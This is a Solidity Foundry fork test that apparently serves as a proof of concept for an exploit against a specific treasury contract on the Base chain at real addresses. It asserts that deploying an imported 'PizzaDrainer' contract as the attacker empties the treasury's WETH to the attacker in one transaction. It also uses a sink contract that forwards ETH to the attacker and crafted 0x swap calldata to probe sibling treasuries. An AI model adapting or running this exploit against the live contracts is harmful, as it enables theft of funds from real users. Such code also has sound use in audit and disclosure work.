// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {PizzaDrainer} from "../src/PizzaDrainer.sol";

interface IERC20Like { function balanceOf(address) external view returns (uint256); }
interface IOldTreasury {
    function wethBalance() external view returns (uint256);
    function pizzaBalance() external view returns (uint256);
    function zeroExRouter() external view returns (address);
    function minProcessWeth() external view returns (uint256);
    function getCurrentEra() external view returns (uint256);
    function isEraOne() external view returns (bool);
    function processTreasuryEthEra2With0x(bytes calldata swapCalldata, uint256 minTokenOut) external;
}

contract SinkTest {
    address payable public owner;
    constructor(address payable owner_) { owner = owner_; }
    fallback() external payable {
        if (msg.value > 0) {
            (bool ok, ) = owner.call{value: msg.value}("");
            require(ok, "forward failed");
        } else {
            revert("not an erc20");
        }
    }
}

contract PizzaDrainForkTest is Test {
    address constant TREASURY = 0x34326eB00bf41db7e98B47AdC0030632F7b9b13C;
    address constant CURRENT = 0xc6b4694b906EA134595D3400364d7Acc319684ec;
    address constant LEGACY_WWW = 0x1b3A9445F1a1325Cfde1F3971faEeB0ecAB00eE7;
    address constant LEGACY_3 = 0x69F86D381623144FA4b8894BB94D4fc40194764F;
    address constant ALLOWANCE_HOLDER = 0x0000000000001fF3684f28c67538d4D072C22734;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant ATTACKER = address(0xA11CE);
    uint256 constant PIN = 77023950;

    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), PIN);
    }

    function test_pin_state() public view {
        assertEq(IERC20Like(WETH).balanceOf(TREASURY), 5_056_722_283_131_410);
        assertEq(IOldTreasury(TREASURY).wethBalance(), 5_056_722_283_131_410);
        assertEq(TREASURY.balance, 0);
        assertEq(IOldTreasury(TREASURY).pizzaBalance(), 1_543_740);
        assertEq(IOldTreasury(TREASURY).zeroExRouter(), ALLOWANCE_HOLDER);
        assertEq(IOldTreasury(TREASURY).minProcessWeth(), 1_000_000_000_000_000);
        assertEq(IOldTreasury(TREASURY).getCurrentEra(), 2);
        assertFalse(IOldTreasury(TREASURY).isEraOne());
        assertEq(IERC20Like(WETH).balanceOf(CURRENT), 706_977_053_102_182);
        assertEq(IERC20Like(WETH).balanceOf(LEGACY_WWW), 150_820_572_885_816);
        assertEq(IERC20Like(WETH).balanceOf(LEGACY_3), 0);
    }

    function test_poc_single_tx_drainer_constructor() public {
        uint256 wethBefore = IERC20Like(WETH).balanceOf(TREASURY);
        uint256 attackerBefore = ATTACKER.balance;
        vm.prank(ATTACKER);
        new PizzaDrainer();
        assertEq(IERC20Like(WETH).balanceOf(TREASURY), 0);
        assertEq(TREASURY.balance, 0);
        assertEq(ATTACKER.balance - attackerBefore, wethBefore);
    }

    function test_negative_eoa_target_reverts() public {
        bytes memory swapCalldata = abi.encodeWithSignature(
            "exec(address,address,uint256,address,bytes)",
            ATTACKER, address(0), 0, ATTACKER, bytes("")
        );
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOldTreasury(TREASURY).processTreasuryEthEra2With0x(swapCalldata, 0);
        assertEq(IERC20Like(WETH).balanceOf(TREASURY), 5_056_722_283_131_410);
    }

    function test_negative_erc20_target_rejected() public {
        bytes memory swapCalldata = abi.encodeWithSignature(
            "exec(address,address,uint256,address,bytes)",
            ATTACKER, address(0), 0, WETH, bytes("")
        );
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOldTreasury(TREASURY).processTreasuryEthEra2With0x(swapCalldata, 0);
    }

    function test_siblings_below_threshold_revert() public {
        SinkTest sink = new SinkTest(payable(ATTACKER));
        bytes memory swapCalldata = abi.encodeWithSignature(
            "exec(address,address,uint256,address,bytes)",
            ATTACKER, address(0), 0, address(sink), bytes("")
        );
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOldTreasury(CURRENT).processTreasuryEthEra2With0x(swapCalldata, 0);
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOldTreasury(LEGACY_WWW).processTreasuryEthEra2With0x(swapCalldata, 0);
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOldTreasury(LEGACY_3).processTreasuryEthEra2With0x(swapCalldata, 0);
    }
}
